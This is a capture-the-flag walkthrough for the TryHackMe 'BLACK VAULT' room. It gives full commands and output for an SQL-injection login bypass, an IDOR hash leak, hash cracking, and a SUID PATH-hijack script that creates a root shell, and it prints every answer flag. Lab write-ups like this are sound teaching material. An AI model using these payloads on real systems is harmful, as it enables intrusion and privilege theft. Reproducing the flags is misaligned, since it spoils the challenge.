# BLACK VAULT — TryHackMe Writeup & Walkthrough (Hard)

![BLACK VAULT — TryHackMe room banner](banner.webp)

> **Official write-up for the [BLACK VAULT](https://tryhackme.com/room/blackvault2c) room on TryHackMe** — a Hard web + Linux privilege-escalation challenge. Full solution with every command, real output and all three flags, written by **amirdecoder**.

**Author:** amirdecoder · **Room:** [BLACK VAULT](https://tryhackme.com/room/blackvault2c) · **Difficulty:** Hard · **Time:** ~180 min · **Category:** Web / Privilege Escalation

---

## Table of contents

1. [Overview](#1-overview)
2. [Reconnaissance](#2-reconnaissance)
3. [SQL injection — authentication bypass](#3-sql-injection--authentication-bypass)
4. [IDOR — reading another user's receipt](#4-idor--reading-another-users-receipt)
5. [Hash cracking (self-contained)](#5-hash-cracking-self-contained)
6. [User flag over SSH](#6-user-flag-over-ssh)
7. [Enumeration](#7-enumeration)
8. [SUID + PATH hijacking → root](#8-suid--path-hijacking--root)
9. [Root flag](#9-root-flag)
10. [Bonus — THE ORIGINAL SIN](#10-bonus--the-original-sin)
11. [Flags summary](#flags-summary)
12. [Vulnerability chain](#vulnerability-chain)

---

## 1. Overview

An invitation-only underground information exchange lost its founder six months ago, leaving one encrypted message behind: *"The vault was never built to protect the secrets."* An anonymous client hires you to recover the original archive.

| | |
|---|---|
| **Room** | [BLACK VAULT — TryHackMe](https://tryhackme.com/room/blackvault2c) |
| **Difficulty** | Hard |
| **Attack surface** | Web (nginx + Flask), SSH, SUID binary |
| **Skills** | SQL injection, IDOR, hashcat, Linux enum, SUID PATH hijacking, OpenSSL |

Only two ports are exposed:

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu-3ubuntu0.18 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
```

---

## 2. Reconnaissance

```bash
nmap -sC -sV -oA blackvault/nmap-all $T
```

```bash
curl -s http://$T/robots.txt
```

```
User-agent: *
Disallow: /archive/
Disallow: /dead-drop/
Disallow: /dashboard

# legacy paths retained for archive migration - ticket #0317
Disallow: /admin/
```

Content discovery with gobuster:

```
/login           Status: 200
/archive         Status: 200
/status          Status: 200
/dead-drop       Status: 308
/robots.txt      Status: 200
```

**Key findings:**

- `/status` reveals `backup-daemon: 02:27 daily`, `api revision 2.4.1 (legacy routes enabled)` and `legacy endpoints: /api/receipts/<id>` — aim there later.
- `/dead-drop` answers **308** because the directory exists. That is the tell: an alternative route is present (kept as a shortcut).
- `/archive` tells the story (founding record, GHOST's quote, ticket #0317) but gives no shell by itself.

---

## 3. SQL injection — authentication bypass

Visit `/login`. Normal credentials fail with `Authentication failed. Invalid credentials or inactive account.`

The login builds its query by string concatenation (source readable later at `/opt/black-vault/app/app.py`):

```python
query = ("SELECT id, username, display_name, role FROM users "
         f"WHERE username = '{username}' AND password_hash = '{pw_hash}' "
         "AND status = 'active' ORDER BY id ASC LIMIT 1")
```

The password is hashed first — the **username** is raw. Payload in the username field:

```
' OR '1'='1' -- -
```

```bash
curl -s -c cookies.txt -d "username=' OR '1'='1' -- -&password=x" \
  -o /dev/null -w '%{http_code}\n' http://$T/login
```

```
HTTP/1.1 302 FOUND
Location: /dashboard
Set-Cookie: session=eyJ1aWQiOjEsInVzZXJuYW1lIjoic3RyYXkifQ...
```

**Why member and not admin:** the tautology matches every active row, `ORDER BY id ASC` keeps it deterministic, and user id=1 (`stray`) is an ordinary member. You get a session — not a shell.

---

## 4. IDOR — reading another user's receipt

The market page links **TX-1042** to `/api/receipts/1042`. Without a session the API answers `401 {"error": "authentication required"}`. With the stolen session:

```bash
curl -s -b cookies.txt http://$T/api/receipts/1042
```

```json
{"amount":"0.00 BTC","courier_account":"courier",
 "created_at":"2026-08-14T02:27:00Z","hash_algo":"sha256","id":1042,
 "item":"Courier Settlement - Legacy Delivery System",
 "note":"Legacy delivery system. Hash never rotated after migration.",
 "owner":"vault_admin",
 "password_hash":"8c8274bd58f23fbfcc029f43aa2259a6561efdfe8eed0bb1a72548124d23d392",
 "status":"closed","type":"courier_settlement",
 "wordlist_ref":"/static/wordlists/night-shift.txt"}
```

**Vulnerability:** insecure direct object reference — the endpoint fetches by id and never compares `owner` to your session. You now hold another account's SHA-256 hash and the exact wordlist it came from.

---

## 5. Hash cracking (self-contained)

```bash
curl -s -b cookies.txt http://$T/api/receipts/1042 | jq -r .password_hash > hash.txt
curl -s http://$T/static/wordlists/night-shift.txt > night-shift.txt

hashcat -m 1400 hash.txt night-shift.txt --quiet --potfile-disable
# or: john --format=raw-sha256 --wordlist=night-shift.txt hash.txt
```

```
8c8274bd58f23fbfcc029f43aa2259a6561efdfe8eed0bb1a72548124d23d392:NightCourier!27
```

The hash, the algorithm and the wordlist are all served by the target — no external rockyou dependency.

---

## 6. User flag over SSH

```bash
ssh courier@MACHINE_IP          # password: NightCourier!27
cat /home/courier/user.txt
```

```
THM{gh0st_l3ft_th3_d00r_0p3n}
```

**Chain so far:** SQLi → session → IDOR → hash → wordlist → credentials → shell.

---

## 7. Enumeration

As `courier` (no sudo):

```bash
id; hostname; ls -la ~
cat ~/notes.txt
ls -la /usr/local/bin/
cat /etc/cron.d/vault-backup
find / -perm -4000 -type f 2>/dev/null
```

```
$ ls -la /usr/local/bin/
-rwxr-xr-x  1 root root   208 ... flask
-rwxr-xr-x  1 root root   217 ... gunicorn
-rwsr-xr-x  1 root root 16464 ... vault-backup

$ cat /etc/cron.d/vault-backup
# BLACK VAULT nightly backup — set by administration, do not modify.
27 2 * * * root /usr/local/bin/vault-backup >> /var/log/vault-backup.log 2>&1
```

Exactly one non-standard SUID binary: **`/usr/local/bin/vault-backup`**, running as root every night at **02:27**.

---

## 8. SUID + PATH hijacking → root

The source ships with the app at `/opt/black-vault/system/vault-backup.c`:

```c
if (setuid(0) != 0) { ... }        /* we are SUID root */
...
char *tar_argv[] = { "tar", "czf", outfile, "-C", DATA_DIR, ".", NULL };
execvp("tar", tar_argv);           /* INTENTIONAL FLAW: PATH lookup */
```

`execvp` resolves `tar` through the **caller's** PATH after the binary has already normalised uid/euid to 0. Plant a fake `tar` and trigger the backup:

```bash
mkdir -p ~/bin
cat > ~/bin/tar <<'EOF'
#!/bin/bash -p
cp /bin/bash /tmp/vaultshell
chmod 4755 /tmp/vaultshell
EOF
chmod +x ~/bin/tar

PATH="$HOME/bin:$PATH" /usr/local/bin/vault-backup
ls -l /tmp/vaultshell
```

```
[vault-backup] secure backup starting
[vault-backup] source:  /opt/black-vault/data
[vault-backup] target:  /var/backups/vault-20261203.tar.gz

-rwsr-xr-x 1 root root 1396520 Dec  3 01:45 /tmp/vaultshell
```

`bash -p` stops the SUID shell from dropping the inherited euid.

---

## 9. Root flag

```bash
/tmp/vaultshell -p -c 'id; cat /root/root.txt'
```

```
uid=1002(courier) gid=1002(courier) euid=0(root) groups=1002(courier)
THM{b4ckup_t00l_n3v3r_trust3d_p4th}
```

---

## 10. Bonus — THE ORIGINAL SIN

```bash
cat /root/black_vault/identity.txt
cat /root/black_vault/transaction_0317.log
cat /root/black_vault/last_message.txt
```

The key format rule is in `last_message.txt`: `codename:vault-id:auth-phrase` (all lowercase).

- `identity.txt` → `codename: GHOST`, `vault-id: BV-0317`
- `transaction_0317.log` → `auth-phrase: never-built-to-protect`

```bash
openssl enc -aes-256-cbc -d -pbkdf2 -iter 100000 -md sha256 -nosalt \
  -pass pass:'ghost:bv-0317:never-built-to-protect' \
  -in /root/black_vault/the_original_contract.enc \
  -out /root/black_vault/contract.txt

tail -3 /root/black_vault/contract.txt
```

```
They read clause 9. They signed anyway.

THE ORIGINAL SIN: THM{th3_an0nym0us_cl13nt_w4s_ins1d3}
```

**The twist:** GHOST was the founder, not a victim. The Review Desk sold client manifests, Administration disabled the auditors — and the anonymous client who hired you is one of the signatories.

---

## Flags summary

| Flag | Location |
|---|---|
| `THM{gh0st_l3ft_th3_d00r_0p3n}` | `/home/courier/user.txt` |
| `THM{b4ckup_t00l_n3v3r_trust3d_p4th}` | `/root/root.txt` |
| `THM{th3_an0nym0us_cl13nt_w4s_ins1d3}` | decrypted contract (bonus) |

## Vulnerability chain

**SQL injection (auth bypass) → session hijack → IDOR → SHA-256 hash + hosted wordlist → credentials → SSH → SUID binary with PATH lookup → root → AES-256 bonus file.**

---

*Write-up by **amirdecoder** for the [BLACK VAULT room on TryHackMe](https://tryhackme.com/room/blackvault2c).*
